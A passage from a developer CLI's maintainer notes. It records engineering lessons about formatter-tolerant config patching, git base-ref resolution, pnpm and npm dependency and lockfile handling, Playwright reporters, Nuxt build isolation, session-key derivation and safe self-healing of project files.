characters), so oxfmt wraps them and adds a trailing comma. Quotes and whitespace
were already normalised, the comma and the padding inside the braces were not, so
`lt dev up` rewrote turboops' `playwright.config.ts` on every run and broke its
`format:check`. oxfmt's default (100) and nuxt-base-starter (180) never wrap
them, which is why it surfaced in only one project. Verified against the real
oxfmt 0.28.0 and turboops' config: inject → format → three re-runs leave the file
byte-identical and `oxfmt --check` green.

**Three rules, all load-bearing:**

1. **Compare semantically — but drop comment lines, do NOT collapse newlines.**
   A `//` comment is terminated by a newline, so a `\s+ → ' '` collapse makes a
   fully commented-out (inert) loader normalise *identically* to a live one: the
   patcher would accept it as up to date and the bridge would silently never load
   `.lt-dev/.env` again, with Playwright falling back to `localhost:3001` —
   possibly a parallel project's stack. `normaliseBridgeBlock` therefore drops
   comment lines entirely (so rewording a comment is free) and only then
   normalises quotes, intra-line whitespace, padding inside brackets and trailing
   commas — never anything that changes what the code does. Measured against a 15-case matrix:
   comment-dropping 14/15, whitespace-collapsing 11/15.
2. **Version the marker; bump `BRIDGE_VERSION` on EVERY block change — including
   a formatting-only one.** Since the content comparison ignores quote style and
   whitespace, a cosmetic fix would otherwise never reach already-patched
   projects. Exactly what 1.32.1's fix would have hit. The version lives in the
   marker, so it survives any reformatting; an unversioned v1 marker parses as 0
   and upgrades cleanly.
3. **Keep the two notions of "already patched" in sync.**
   `dev-ticket.ts#isPristineLtDevPatch` re-derives `autoPatch(HEAD blob)` and
   compares to the working tree to decide whether `lt ticket stop` may discard a
   dirty config. When the patcher started tolerating formatter drift, that check
   still compared byte-for-byte — so a merely reformatted config read as *real
   developer work* and the worktree removal was refused. It now routes both sides
   through `canonicaliseBridgeSpan`, which canonicalises **only** the marker span
   and leaves every other byte exact — being lenient outside the markers could
   silently discard genuine work.

**Do not state a formatter's default in a comment without checking it.** A
docs-review verified oxfmt 0.59.0 (as shipped by nuxt-base-starter, no config)
normalises to SINGLE quotes, while a real vendored project showed a
double-quoted block — i.e. the direction is project-specific. The original
comment asserted the opposite of the verified behaviour, which is the same
misconception that produced the 1.32.1 approach. Say "project-specific", not a
vendor name.

### The base branch is not called `dev` everywhere — never hard-code it <!-- Added: 2026-07-13 -->
`lt ticket start` created its worktree from a hard-coded `origin/dev`, so it died with
`fatal: invalid reference: origin/dev` in every repo that names its integration branch
differently — `nest-server` uses `develop`, GitHub defaults to `main`.
**Rule:** resolve the base ref, never assume it. `dev-ticket.ts#resolveBaseRef` probes
`origin/dev` → `origin/develop` → the remote's HEAD (`git symbolic-ref refs/remotes/origin/HEAD`)
→ `origin/main` → `origin/master` → the same names as LOCAL branches (repo without a remote),
and returns `ref: null` when none exists instead of guessing. An explicit `--base` always
wins and is reported as *missing* when it doesn't resolve — it must never silently fall back
to a guessed branch. On `ref: null` the command ASKS (select from `listBaseRefChoices`, plus a
free-text escape hatch, re-asked until `gitRefExists`); non-interactive callers
(`isNonInteractive` — CI / AI agents) get a hard error pointing at `--base`. `git fetch` is
best-effort (warn + continue on failure) so an offline repo still resolves against local refs,
and base-ref resolution is skipped entirely when the branch already exists (`worktreeAdd` then
just checks it out).

### A `pnpm-workspace.yaml` is NOT a workspace marker by itself <!-- Added: 2026-07-10 -->
Since pnpm 10/11, `pnpm-workspace.yaml` is also the canonical home for
workspace-scoped **settings** (`overrides`, `allowBuilds`,
`onlyBuiltDependencies`, `minimumReleaseAge*`) — pnpm 11 silently ignores those
keys in `package.json#pnpm`. Both `nest-server-starter` and the
`nuxt-base-template` therefore ship a **settings-only** `pnpm-workspace.yaml`
(no `packages:`) while being plain single-package projects.
`workspace-integration.ts#hasWorkspaceMarker` treated the file's mere existence
as a workspace marker, so `dev-project.ts#resolveLayout` classified every
standalone starter as a monorepo, looked for `projects/api` + `projects/app`,
found neither, and `lt dev up` / `lt dev init` aborted with *"No API or App
project detected at this path"* — standalone App-only **and** API-only projects
could not be started at all.
**Rules:**
- Only a `pnpm-workspace.yaml` with a non-empty `packages:` list counts
  (`pnpmWorkspaceDeclaresPackages`, parsed via `js-yaml`; unparseable YAML → not
  a marker, let the other markers decide). Mirrors the existing non-empty check
  on `package.json#workspaces`.
- A workspace marker alone never wins: `resolveLayout` selects the monorepo
  layout only when `projects/api` or `projects/app` actually exists, else it
  falls through to the standalone probe. This also covers npm workspaces using
  `packages/*` and a bare `projects/` dir (a fresh lt-monorepo clone ships only
  `projects/.gitkeep`).
- `dev-identity.ts#detectStandaloneKind` is the single source of truth for
  "is this an API / an App?", shared by `buildIdentity` (URLs) and
  `resolveLayout` (which processes to spawn) so identity and layout can never
  disagree. All three shapes are valid: api+app, api-only, app-only.
- `lt dev up` prints the `db:` line only when an API is present — an App-only
  project has no Mongo database.

### `npm run check` has a vulnerability gate; vulns are pinned via `overrides` <!-- Added: 2026-06-16 -->
`npm run check` is `bash scripts/check.sh` (was a bare `npm install && … && build`
chain that ran **no** audit). The script's **first** step is a vulnerability gate:
`npm audit --audit-level=low` — ANY finding aborts the pipeline before building on
vulnerable deps. Bypass explicitly with `npm run check --force` (npm sets
`npm_config_force=true`, read by the script) or `npm run check -- --force`
(forwarded arg); `npm run check:audit` runs only the gate (`--audit-only`).
`check.sh` is a single orchestrator (not an `&&` chain) precisely so `--force`
reaches it reliably — args appended to an `&&` chain only hit the LAST command.
**Fixing vulns:** transitive CVEs are pinned in the npm `overrides` block (mirror a
human-readable reason into the sibling `//overrides` doc object), e.g. `form-data`
4.0.6 (GHSA-hmw2-7cc7-3qxx), `@babel/core` 7.29.7 (GHSA-4x5r-pxfx-6jf8).

**An override is only done when BOTH npm generations accept the lockfile** (2026-11-03).
`minimatch` GHSA-g3hv-75wg-m249 (`<11.0.1`) and `glob` GHSA-3g3m-2fjr-6pw4 (`9.0.0`–`14.0.1`)
are fixed only in new majors. The first attempt, a global `minimatch@>=4 <11.0.1` override plus a
scoped DOWNGRADE for the one consumer that cannot use 11, passed lint and all tests under npm 11.6
and failed `npm ci` under npm 10 (CI's Node 20): `Missing: glob@13.0.6 / minimatch@10.2.6`. npm
10 even rejected a lockfile it had written itself. What both accept is scoped UPGRADES per
consumer and no global key (`package.json#overrides`, reasons in `//overrides`). **Rules:**
- Check every override change with `npx -y npm@10.9.2 ci --dry-run --ignore-scripts` AND
  `npm ci --dry-run --ignore-scripts`. Both validate the lockfile without installing, so a
  variant costs seconds.
- Before `npm install --package-lock-only`, delete the `packages` entries of every node the new
  overrides should move (and their deps). npm keeps a nested node that is already in the lockfile,
  and the result then looks consistent while the override never applied (the first scoped variant
  still had `minimatch` 10.2.6 in five places).
- A ranged key for a package that is also a direct dependency fails with `EOVERRIDE` when the range
  covers the direct version (`rimraf@>=4`). A scoped `"rimraf": { "glob": "$glob" }` is fine.
- `rimraf` is gone as a dependency: it only served `clean-build` and `reinit`, which now call
  `node scripts/rm.mjs` (`fs.rmSync`). `fs-jetpack`'s own `rimraf` 2 stays. Since 2026-12-05 its
  `glob` is the direct `glob` 15 instead of 7.2.3, which GHSA-c6wh-w8c3-cv3g (`<=14.0.5`) covers
  with no patched 7.x. That is safe only because fs-jetpack calls rimraf with `disableGlob: true`
  (sync and async), so rimraf 2 loads glob but never calls its callback API, which 9+ removed.
- Two dev-only advisories had no usable fix and went with the tools that pulled them in (see
  "jest → vitest, and ESLint without import-x"): `eslint-plugin-import-x` 4.17.1 (latest, pinned
  by `@lenne.tech/eslint-config-ts` 2.3.0) does `import { makeRe } from 'minimatch'`, which 11
  removed; `deepmerge` (GHSA-gcqx-w48m-w2h4, no patched release) came only through `jest-config`.
  `npm audit` is clean since.

`js-yaml` is at **5.5.0** (raised from 4.3.2 on 2026-10-24; 4.3.2 had fixed GHSA-5p4m-2wfm-xmqj
and GHSA-2883-xcg3-v3hh). It is a direct production dependency of this CLI. **Load YAML only
through `src/lib/yaml.ts#loadYaml`, never with js-yaml's `load()`.** 5.x `load()` throws on
a source without a document (empty file, comments only), where 4.x returned
`undefined`/`null` and every call site reads that as "no content"; and 5.x's core schema
has no `!!merge`, so `<<: *defaults` arrived as a literal `'<<'` key. `loadYaml` restores
both (`loadAll` + `CORE_SCHEMA.withTags(mergeTag)`). It stays on the 1.2 core schema on
purpose: `no`/`off` must remain STRINGS for the allowBuilds deny logic, so `YAML11_SCHEMA`
is not a shortcut. Dates now stay strings (4.x built a `Date`, and a dump-back wrote
`…T00:00:00.000Z`); `!!omap`/`!!pairs`/`!!set` throw. `dump()` is used directly; the test
suite showed no output difference for the files the CLI writes. 5.x ships its own types, so
`@types/js-yaml` is gone.

The dev-only 3.x path (ts-jest > @jest/transform > babel-plugin-istanbul >
@istanbuljs/load-nyc-config, which requests `^3.13.1`) left with jest on 2026-11-03, and the
consumer-scoped override `"@istanbuljs/load-nyc-config": { "js-yaml": "$js-yaml" }` with it.
What follows is kept for the two npm facts at its end. History:
until 2026-09-14 the same override existed for the `!!omap` advisory; it was dropped
when js-yaml backported that fix to 3.15.1/3.15.2. On 2026-10-06 GHSA-hp3w-g68c-fv3c
(sprintf-js, DoS, advisory range ALL versions) brought it back: js-yaml 3.x needs
argparse 1.x, argparse 1.x needs sprintf-js, and every link is at its latest release.
Only js-yaml 4+ leaves the chain (argparse ^2 / ^3 have no sprintf-js). Two facts that cost
time: a top-level `js-yaml@<x` selector does **not** reach that nested path in npm,
only the consumer-scoped form does; and `npm install` does **not** re-resolve a nested
node already in the lockfile when you add an override for it (`npm ls` then reports it
`invalid`): delete that node's `packages` entries (here `…/load-nyc-config/node_modules/{js-yaml,argparse}`)
and the matching `node_modules` dirs, then install. The export-shape check still holds
(`index.js:80` calls `.load`, which 5.x still has and which behaves like 3.x `safeLoad`; it
only runs for a `.nycrc.yaml`, which this repo does not have).

### `lt fullstack init` used to exit 0 on EVERY error path <!-- Added: 2026-08-23 -->
A gluegun command that `return`s leaves the process at exit code 0. Until 1.43.0 every
failure in `fullstack/init.ts` — clone failed, `pnpm install` aborted, invalid flag
value, target dir exists — printed red and reported SUCCESS to `$?`. A CI job or agent
checking the exit code saw a half-built workspace as a good scaffold.
**Rule:** every early `return` on an error path calls `failRun(toolbox)` first
(`src/lib/fail-run.ts`), which sets `process.exitCode = 1` guarded by
`!parameters.options.fromGluegunMenu` — the same guard the other exit-code call sites
use (`dev test`, `dev tunnel`, `tools ocr`, `workspace-integration`).
`process.exitCode`, never `process.exit()`: the latter can truncate the spinner's own
failure message. **`add-api.ts` and `add-app.ts` are covered too, and that is not
optional** — `init` DELEGATES to them inside an existing workspace, so covering only
`init.ts` made the exit code depend on which directory the user was standing in.
`__tests__/fullstack-init-exit-code.test.ts` enforces it from both sides: a structural
walk over every bare `return;` in all three files, plus one real `spawnSync` that
asserts exit 1 for an existing target directory.

### Vendoring makes the framework's `allowBuilds` the PROJECT's problem <!-- Added: 2026-08-23 -->
The vendor conversion resolves the core's import closure into direct dependencies, so
packages only nest-server knew about (`bullmq` → `msgpackr` → `msgpackr-extract`)
become the generated project's own. pnpm 11 does not treat an unlisted build script as
"deny" — it ABORTS with `ERR_PNPM_IGNORED_BUILDS`, i.e. a project that cannot be
installed at all. nest-server's `pnpm-workspace.yaml` is not in its npm tarball, so the
clone during conversion is the only moment it can be read;
`adoptUpstreamBuildAllowlist` snapshots it there. **Additive only** — and "already
decided" is judged on the RAW key, never on a boolean-narrowed copy: `loadYaml` uses the
YAML 1.2 core schema, so `esbuild: no` / `off` are STRINGS, and narrowing first turned
a maintainer's deny into "no opinion" and adopted upstream's `true`.

The same file carries `peerDependencyRules`, and the same gap opened there (smoke test,
CLI 1.56.0): the closure made `typeorm` 1.1.2 and `ioredis` 6 direct dependencies, typeorm
peer-wants `ioredis ^5.0.4`, and nest-server's `'typeorm>ioredis': '6'` stayed behind, so
the root `check:peers` failed the first `pnpm run check` of every vendor project.
`adoptUpstreamPeerRules` (`src/lib/adopt-upstream-peer-rules.ts`) adopts an
`allowedVersions` rule when the package it is about (the parent of `parent>peer`, else the
peer) is a dependency of the project after the merge; additive like the build allowlist.
`ignoreMissing` / `allowAny` name no parent and are not adopted. **When nest-server adds
another workspace setting that its own dependencies need, the conversion has to carry it
too**, and `scripts/test-vendor-init.sh` runs `pnpm peers check` at the root for that
reason. Two traps the first version fell into, both found in review:
- **Never re-dump a project's `pnpm-workspace.yaml` to add one entry.** `dump()` keeps only
  what `extractKeyComments` carries (first-level entries and list items), so a standalone
  vendor project (`lt server create --framework-mode vendor`, no hoist afterwards) lost about
  240 lines of the starter's policy text, and `lt server convert-mode` the user's own. The
  rule now goes in as TEXT, with its upstream comment, and the result is parsed back and
  compared with the intended value; only a shape it cannot place (flow style) falls back to
  the dump. `adoptUpstreamBuildAllowlist` still re-dumps; it adopts nothing against the
  current starter, which is the only reason that has not bitten yet.
- **After a hoist, `projects/api` has no settings file.** `lt fullstack convert-mode --to
  vendor` on an npm-mode workspace runs the same conversion, finds nothing to extend and
  never hoists again. `pnpmSettingsDir` (`workspace-integration.ts`) then targets the
  workspace root, but only for the exact `<root>/projects/api|app` shape, so a marker in an
  unrelated parent directory never receives the settings.

In `lt fullstack init` the hoist still drops the comment above an adopted selector
(`extractKeyComments` stops one level above `allowedVersions` entries); the value arrives.

### A `nuxt/schema` augmentation is harmless in node_modules and fatal as project source <!-- Added: 2026-08-23 -->
nuxt-extensions' `runtime/types/module.ts` augments `PublicRuntimeConfig` under BOTH
`nuxt/schema` and `@nuxt/schema`; the former re-exports the latter, so it is ONE
interface decorated twice. In npm mode the file never enters the consumer's program.
Vendoring copies it to `app/core/`, the project's `include` picks it up, and it closes a
cycle with Nuxt's generated `interface PublicRuntimeConfig extends UserPublicRuntimeConfig`
→ TS2310, which `skipLibCheck: true` HIDES. Visible symptom: every `config.public.*`
infers as `unknown` in every vendor-mode project (the default for `lt fullstack init`).
Diagnose with `npx vue-tsc --noEmit -p .nuxt/tsconfig.json --skipLibCheck false | grep TS2310`.
`stripVendorSchemaAugmentation` removes it during conversion and leaves a note in its
place; a block it cannot parse is WARNED about rather than silently retained, because
silence there means the bug ships and the conversion still reported success.
Measured 2026-08-22. General rule: a transform that turns package typings into project
source owns what that change of status implies.

### A command's `help` export must ride on `module.exports =`, not a bare `export const` <!-- Added: 2026-07-19 -->
Gluegun command modules export the command via `module.exports = XCommand`, which
**reassigns** `module.exports` and clobbers any `exports.help` a sibling
`export const help: CommandHelp` set earlier (the classic CJS/ESM interop trap: after
the reassignment the `exports` alias is detached from `module.exports`).
`loadCommandHelp` (`src/lib/command-help.ts`) reads `mod.help || mod.default.help` off
the REQUIRED module — i.e. off `module.exports` — so a bare `export const help` is
invisible and `--help-json` stays `richHelp: false`. **Rule:** attach `help` to the
exported object: `module.exports = Object.assign(XCommand, { help })` (keep the
`export const help: CommandHelp` too, for the type + importers). The first help export
in the repo lives in [src/commands/dev/up.ts](src/commands/dev/up.ts); verify the
wiring with `lt dev up --help-json` → `richHelp: true` listing the command's own options.

### A CLI `--reporter` REPLACES playwright.config.ts's reporter list — never inject it into a sharded/test run <!-- Added: 2026-07-24 -->
Playwright applies a CLI `--reporter` as an OVERRIDE, not an append —
`Runner._parseConfig` does `result.reporter = [...configOverrides.reporter]`
(`playwright/lib/runner/index.js`, verified against playwright 1.61.1) — so passing
it drops EVERY reporter a project wired into `playwright.config.ts`. `lt dev test
--shard` used to hand each shard `--reporter=line`, silently clobbering a project's
release-gate reporter (a project's DEV-2098 `no-skips.reporter.ts`, which turns a run RED
when a spec is skipped) → a skipped spec passed with exit 0 under `--shard`
(DEV-2676). Fix: `buildShardPlaywrightInvocation` ([src/lib/dev-test-session.ts](src/lib/dev-test-session.ts))
passes NO `--reporter` and lets the project config own the list — Playwright
auto-prepends a compact `line` (local) / `dot` (CI) reporter when none of the
configured ones `printsToStdio()` (`runner/index.js`: `reporters.unshift(!process.env.CI
? new line_default() : new dot_default())`), so the captured per-shard log stays
readable — and isolates the one shard-hostile reporter (HTML) per shard via
`shardReportDir()` + `PLAYWRIGHT_HTML_OUTPUT_DIR` + `PLAYWRIGHT_HTML_OPEN=never`
(both env vars inert without an HTML reporter, so the fix stays generic). **Rule:**
never inject a config-REPLACING CLI flag (`--reporter`) into a run that must honour a
project's release-gate reporters; isolate a shard-hostile reporter through its own
env vars instead. The pure `shardReportDir(root, index)` + `buildShardPlaywrightInvocation`
helpers are unit-tested in `__tests__/dev-test-session.test.ts` so the reporter
contract can never silently regress.

**To ADD a reporter, use `PW_TEST_REPORTER`** (1.64.1, ADR-047). Playwright's
`createReporters` appends the one it names to the configured list (read since at least
1.40). `lt dev test` needs it because Playwright exits 0 when every test was skipped,
and the command used to print "Tests passed." for a suite whose 49 specs had all
skipped themselves. Both App runners load `src/templates/dev-test/outcome-reporter.cjs`
that way; it writes one count file per Playwright process into `LT_DEV_TEST_OUTCOME_DIR`
(a temp dir), and `dev-test-outcome.ts#judgeTestRun` fails a run with no passed test.
The reporter must answer `printsToStdio()` with `false`: a reporter without the method
counts as printing, and Playwright then drops its default line / dot reporter for every
project whose own reporters are silent. The variable is undocumented, so missing counts
fall back to the exit code and say so; `__tests__/dev-test-outcome-e2e.manual.ts`
checks it against a real Playwright.

### Nuxt's lock is on the BUILD DIR — a shared `.nuxt` aborts the second command, it doesn't race it <!-- Added: 2026-07-31 -->
`@nuxt/cli` takes its lock ON the build directory (`acquireLock(nuxt.options.buildDir)`).
So a `lt dev test` build next to a parked `lt dev up` did not interleave writes into
`.nuxt` — it **aborted** with `Another Nuxt dev is already running (PID N)`. The test
app never came up and every spec then failed on a missing selector, i.e. the symptom
reads as *broken specs* while the cause is pure infrastructure. That mis-signal is
what made it expensive (DEV-2715). `bringUpTestSession` therefore pins
`NUXT_BUILD_DIR=.nuxt-test` and, on a SECOND independent axis,
`NITRO_OUTPUT_DIR=.output-test` (DEV-2724) — `buildDir` and Nitro's `output.dir` are
unrelated knobs, so isolating the first left `.output/` shared, and this stack serves
the production bundle and rebuilds every run, overwriting the tree a local
`pnpm run build` was serving.

**Neither variable is framework-native.** Verified against `@nuxt/schema` 4.4.8,
`nitropack` 2.13.4 and `c12`: none of them reads either name. Only the project's
`nuxt.config.ts` opens the lever (`buildDir: process.env.NUXT_BUILD_DIR || '.nuxt'`,
`nitro.output.dir: process.env.NITRO_OUTPUT_DIR || '.output'`) — `nuxt-base-starter`
≥ 2.16.0 ships both. Never write "unlike NUXT_BUILD_DIR, …": that asymmetric contrast
silently promotes one of them to a framework feature and makes readers forward only
the other. A project that forwards neither still works, it just loses the isolation,
which is why `testAppEntryCandidates()` keeps `.output/server/index.mjs` as a
fallback — with the isolated dir FIRST, because `.find()` takes the first hit and a
stale `.output/` from an earlier local build is the normal case.

**A new build dir is a new name three other matchers must learn.** All three match
whole path SEGMENTS, so `.nuxt` never covers `.nuxt-test`:
`dev-ticket.ts#GENERATED_PATHS` (else `lt ticket stop` sees a 300 MB build tree as
uncommitted work and REFUSES to remove the worktree), the project's `.gitignore`
(`addToGitignore(appDir, '.nuxt-*' / '.output-*')` in `bringUpTestSession`, for
projects predating the starter's globs), and `vscode-settings.ts#MEMORY_PROFILE`
(`**/.nuxt*/**`, else the memory profile watches and indexes the very trees it exists
to exclude). `tearDownTestSession` removes the suffixed dirs — never the bare ones,
which belong to the developer's own build — and only for the stack that BUILDS them
(unsharded, or shard 1). Every bring-up starts with a silent teardown of its own stack,
so shard 2 used to delete the build shard 1 had just produced, found no entry, and fell
back to `nuxt dev` on the same `.nuxt-test` (DEV-4180, 22 unrelated spec failures in
a customer project). A sibling shard without an entry now aborts (`testAppStartPlan`) instead of
starting a second `nuxt dev` there.

### An out-of-sync lockfile is invisible to `npm install` — and only an npm you no longer run can write it <!-- Added: 2026-09-02 -->

`npm ci` on this repo failed with `Missing: @emnapi/core@1.11.3 from lock file` while every
pipeline stayed green, because nothing here ran `npm ci` — `scripts/check.sh` and both GitHub
workflows used `npm install`, which happily installs around a lockfile that disagrees with
`package.json`. The drift entered at 1.42.0 and survived two more releases.

**The trap is that the naive fix is a silent no-op.** `@napi-rs/wasm-runtime` 1.x moved
`@emnapi/core` / `@emnapi/runtime` from `dependencies` to `peerDependencies`, and the only path
to them here is both dev-only and optional (`eslint-plugin-import-x` / `jest-resolve` →
`unrs-resolver` → `@unrs/resolver-binding-wasm32-wasi`, `cpu: wasm32` → `@napi-rs/wasm-runtime`).
npm **>= 11.5.0** (arborist 9.1.3) deliberately prunes nodes that are both peer and optional from
the ideal tree, so it never writes them; npm **<= 11.4** still demands them and fails. So
`npm install`, `npm install --package-lock-only`, `--force` and `--cpu=wasm32` all changed
nothing on npm 11.6 — the modern npm cannot repair the file, and regenerating it with an old npm
makes it oscillate by ten lines on every `check`.

**Rules:**

- **Declare the peer explicitly** (here: both `@emnapi/*` as devDependencies). That is the remedy
  arborist's own source comment names — an optional peer stops being optional once a root
  dependency requires it — and it is the only one both npm generations agree on. Verified across
  npm 10 → 11.6, and `npm install` no longer strips it. **Removed again on 2026-11-03:** both
  consumers (`eslint-plugin-import-x`, `jest-resolve`) left the tree, the lockfile has no
  `@emnapi` node any more, and `npm ci --dry-run` passes on npm 10.9.2 and 11.6 without them.
- **Document it next to the entry.** `//devDependencies` in `package.json` mirrors the existing
  `//overrides` convention and carries the removal condition, so an unused-looking dependency is
  not deleted by the next maintenance pass.
- **A fix nothing enforces comes back.** `.github/workflows/build.yml` now runs `npm ci`, so a
  lockfile that drifts again fails CI instead of shipping. Node 22 there (Node 20 until vitest 5
  required 22.12) means npm 10, the strict generation, which is what makes the guard meaningful.
- **When a lockfile claim disagrees with your machine, check the npm version before the file.**
  This one reproduced on npm <= 11.4 and passed on 11.5+; "works for me" was a version, not a
  mistake by the reporter.

### The built Nitro server reads no `.env` — what `nuxt dev` got for free is missing under `lt dev test` <!-- Added: 2026-09-02 -->

`lt dev up` runs the App via `nuxt dev`, which loads the project's `.env`. `lt dev test` serves
the **built** Nitro server (`node .output*/server/index.mjs`), which reads only `process.env`. So
every key a project keeps in `.env` and never exports silently vanishes in the test stack. Nitro
*does* apply `NUXT_*` runtime-config overrides from `process.env` at runtime, which is why the fix
is always "inject it into the spawn", never "bake it into the build".

Worked example: Nuxt/h3 sessions need a password of at least 32 characters — an **absent** one
throws `H3Error: Empty password`, a **short** one `Password string too short (min 32 characters
required)`. Two distinct errors from `iron-webcrypto` (`minPasswordlength: 32`), reached via h3's
`seal`/`unseal`; quoting the first while describing the second sends a debugger hunting for a
string that is never printed. Without a password every login answered 500 and **42 of 92 Playwright
specs failed on assertions unrelated to their subject** — the same expensive mis-signal as the
`.nuxt` build-dir lock above: it reads as a broken suite while being pure infrastructure.

**Rules for adding such a key to `buildDevEnv`:**

- **Let the project win, and mean it.** Precedence is shell export → the app's own `.env` (read via
  the optional `appDir` input) → the derived fallback. Consulting only `baseEnv` is not enough: a
  project keeps this kind of value in `.env`, and dotenv-style loaders do not override an
  already-set `process.env` key — so an injected value silently beats the project's own file, in
  `nuxt dev` too. Forwarding the `.env` value explicitly is also what fixes the built server for
  exactly those projects.
- **Derive it, never randomise it.** A fresh value per run logs everybody out on every restart.
- **Key it on the slug, and do not claim shards agree — they deliberately do not.** `testStackNames`
  suffixes `-test-N`, so the dev stack, the test stack and each shard stack get DIFFERENT values.
  That is the point: it makes the key a cross-wiring guard, so one stack's cookies can never
  validate against another's.
- **Salt anything that seals or signs.** The slug is public — it is the app's hostname
  (`<slug>.localhost`), an Angular app ships it as `NG_PUBLIC_STORAGE_PREFIX` in every SSR payload
  (and every Nuxt one carries it in `NUXT_PUBLIC_SITE_URL` / `NUXT_PUBLIC_API_URL`), and `lt dev tunnel` can put
  that app on a public URL. `sha256('lt-dev:session:<slug>')` therefore handed any visitor the key sealing its
  sessions. The salt (`~/.lenneTech/dev-session-salt`, 0600, created with `wx` so parallel shards
  cannot race to two different salts) keeps determinism and removes the guessability. Deriving a
  credential from a public identifier is zero entropy however good the hash is.
- **A new key is a new name SIX enumerations must learn:** the `dev-env.ts` file-header
  "Cross-wiring protection" list, the `ENV builder` row of the touchpoint table above, the
  "Cross-wiring protection" paragraph below it, `dev-env-bridge.ts#writeEnvBridge` (external
  runners), `dev-patches.ts#patchClaudeMd` (consumer projects' Claude sessions), and both env-var
  tables in `docs/commands.md`.
- **Say who consumes it.** `NUXT_SESSION_PASSWORD` is inert for the standard lt stack —
  nuxt-base-starter and nuxt-extensions authenticate via Better Auth, not h3 sessions. It helps
  only projects that added h3 `useSession` / `nuxt-auth-utils` on top. A key listed in the
  injected-CLAUDE.md block next to `BASE_URL` reads as load-bearing everywhere unless you say so.
- **The bridge file is now credential-bearing.** `.lt-dev/.env` carries the sealing key, so it is
  written 0600 (and chmod'ed on rewrite, since `mode` only applies on create). Its header used to
  promise "no secrets" — a promise a later reviewer would have relied on.
- **A build dir built with that env carries it too.** `.output-test/` freezes the value as a Nitro
  runtime-config default, so the root `.dockerignore` needs `**/.output-*` and `**/.nuxt-*` —
  `**/.output` matches a path component exactly and covers neither.

### `oxlint.json` is not an oxlint config — and loading the real one is not neutral <!-- Added: 2026-09-14 -->
oxlint only auto-discovers `.oxlintrc.json` (`-c` default `./.oxlintrc.json`). nuxt-base-template
and nuxt-extensions shipped `oxlint.json`, so the project rules never applied. Verified with oxlint
1.67.0: a `no-console: error` rule in `oxlint.json` reports nothing, the same file as
`.oxlintrc.json` reports the call. `lt fullstack update` renames it via
`healOxlintrcFilename` (`src/lib/heal-oxlintrc.ts`): `git mv` for a tracked file, refuses a dirty
or symlinked one, never merges when both exist, and follows `-c`/`--config oxlint.json` references
in the app's package.json. `lt dev doctor` warns while only `oxlint.json` exists.
**The trap is the gate.** Loading the config enables rules like `no-console`, and oxlint's
suggestion for it is "Delete this console statement". Any auto-fix that still passes
`--fix-suggestions` would apply it. Checking only the root `scripts/check.mjs` is not enough: the
root wrapper runs each project's `lint:fix` script, and apps from the old template carry
`oxlint --fix --fix-suggestions` there and in their own `scripts/check.mjs`. So `lt fullstack
update` runs three steps in order: `healCheckWrapper` (root wrapper) →
`healDangerousOxlintFixFlags` (removes `--fix-suggestions` and `--fix-dangerously` as plain
arguments from root/app `package.json` incl. inline lint-staged, lint-staged configs and the app's
`scripts/check.mjs`; tracked-and-clean files only, never through a symlink, textual so formatting
survives) → `healOxlintrcFilename`, whose gate re-checks all of those files plus the root wrapper
and refuses while any still USES a flag. `lt dev doctor` warns on the same finding.
**Match a use, not a mention:** the current templates carry the comment "Never
`--fix-suggestions`". A plain `includes` check counted that and blocked the rename in apps that
were already fixed; `DANGEROUS_FIX_FLAG_USE` requires whitespace or a quote before the flag.

### A destructive self-heal must prove the hazard, not fail to recognise a guard <!-- Added: 2026-07-31 -->
Anything the CLI writes ONCE into a generated project has no update path — the core
updater only touches `src/core/`. `migrations-utils/migrate.js` is the example:
projects converted before the template stopped requiring `ts-node` unconditionally
kept a store that dies with `Cannot find module 'ts-node'` in the pruned production
image, silently, because `docker-entrypoint.sh` degrades a migration failure to a
warning on purpose. Hence `healVendorMigrateStore` in `lt fullstack update`, next to
`healCheckWrapper` / `healVendorClaudeMd`.

**The trap is the detection direction.** The first version asked "can I SEE a guard?"
and treated "no" as proof that none exists — it knew exactly two shapes
(`require.resolve` probe, `try {`), so a production-safe
`if (!fs.existsSync(compiled)) require('./ts-compiler')` read as broken and was
replaced. And the replacement is NOT behaviour-neutral: the bundled template
hardcodes the collection name and takes its URI from `./mongo-uri`, so the project's
ledger came back EMPTY and the next `migrate:up` re-ran every historical migration
against the live database.

**Rules for any heal that overwrites project code:**
- Prove the hazard positively (`hasTopLevelTsCompilerRequire`: the require must be a
  TOP-LEVEL, unconditional statement). Everything conditional is the project's own
  solution. "Unrecognised" ≠ "absent".
- Decide on the **AST**, not on regex-stripped text. A regex has no
  string/template/regex-literal state, so a `/*` or `//` inside a literal erases the
  guard from the analysed text and triggers the overwrite. A TS *scanner* is not the
  fix either — see "Blanking comments with a bare `ts.createScanner` quietly stops
  working" below. Parse.
- Establish recoverability directly: empty `git status --porcelain` does NOT mean
  "committed", it also means ignored / untracked / not a repo — precisely the cases
  where nothing can be recovered. Use `git ls-files --error-unmatch`, write a `.bak`
  when git has no copy, skip a tracked-but-dirty file, and write via temp+rename.
- Never write through a symlink.

### An asset installed into a project must ship its whole import closure — and move atomically <!-- Added: 2026-08-23 -->
`healCheckWrapper` copied exactly one file, `scripts/check.mjs`. When the wrapper grew
a relative import (`./build-test-gate.mjs`), every project migrated by
`lt fullstack update` got a `check` whose FIRST import resolves to nothing:
`ERR_MODULE_NOT_FOUND` before step one — and the CLI reported success, because it had
copied the file it was asked to copy.
**Rule 1 — derive the set from the asset's own imports** (`resolveCopySet`, transitive,
matching BOTH quote styles: these templates are formatted by the *consuming* project,
so their quote style is not ours to assume; resolved against the IMPORTING file and
including subdirectories like `./lib/…`, but never outside the asset dir). Deriving from "every `.mjs` in the
directory" is the tempting shortcut and is wrong in the other direction — it turns the
template dir into a live namespace over the project's `scripts/`, so any file a future
contributor drops there lands in every user project.
**Rule 1b — an import is not the only way to need a file.** `resolveCopySet` follows
IMPORTS. A sibling the wrapper STARTS (`node scripts/x.mjs`, `spawn`, `execSync`) is
invisible to it: the file is never shipped, and only the generated project breaks.
`spawnedSiblings` (`src/lib/check-wrapper-release.ts`) therefore scans for
`scripts/<name>` inside string literals, and `fetchCheckWrapperRelease` REFUSES such a
release rather than install it incomplete — whether the file belongs in the wrapper's
import closure or whether lt-monorepo should drop the call is a human decision, and a
wrong automatic answer in either direction is expensive.
Two things that cost a draft each, both worth keeping:
- **Skip comment LINES, do not trust `stripComments` here.** These templates document
  their own behaviour in backtick-quoted prose, and a backtick is a string delimiter to
  a regex: the first draft reported `bash scripts/audit.sh` out of a comment and would
  have refused every release from then on.
- **`stripComments` silently degrades on this file.** Measured by stripping growing
